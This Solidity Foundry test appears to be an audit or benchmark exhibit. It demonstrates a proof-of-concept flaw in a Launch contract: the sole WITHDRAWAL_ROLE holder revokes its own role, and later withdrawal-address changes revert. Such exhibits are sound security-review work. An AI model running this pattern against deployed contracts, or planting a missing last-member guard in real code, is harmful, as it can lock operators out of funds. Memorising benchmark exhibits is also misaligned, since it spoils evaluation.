// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_530_L04_r2 is ExhibitHarness {
    // The withdrawal address is a distinct operational address, not the owner/admin.
    address constant WITHDRAWAL = address(4);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(WITHDRAWAL);
        _protocol(address(launch));

        bytes32 role = launch.WITHDRAWAL_ROLE();

        // Probe before: sole withdrawal role member performs a legitimate operation
        bytes memory dataBefore = abi.encodeWithSelector(Launch.setWithdrawalAddress.selector, address(0xBEEF));
        vm.startPrank(WITHDRAWAL);
        bool okBefore = _probe("setWithdrawalAddress", address(launch), dataBefore);
        vm.stopPrank();
        assertTrue(okBefore, "legit op should succeed before attack");

        // Attack: the sole role member (attacker) removes itself; no last-member guard
        vm.prank(WITHDRAWAL);
        launch.revokeRole(role, WITHDRAWAL);

        assertEq(launch.getRoleMemberCount(role), 0, "role should be empty after self-removal");

        // Probe after: a fresh legitimate operation of the same kind now reverts
        bytes memory dataAfter = abi.encodeWithSelector(Launch.setWithdrawalAddress.selector, address(0xCAFE));
        vm.startPrank(WITHDRAWAL);
        bool okAfter = _probe("setWithdrawalAddress", address(launch), dataAfter);
        vm.stopPrank();
        assertFalse(okAfter, "legit op should revert after attack");
    }
}
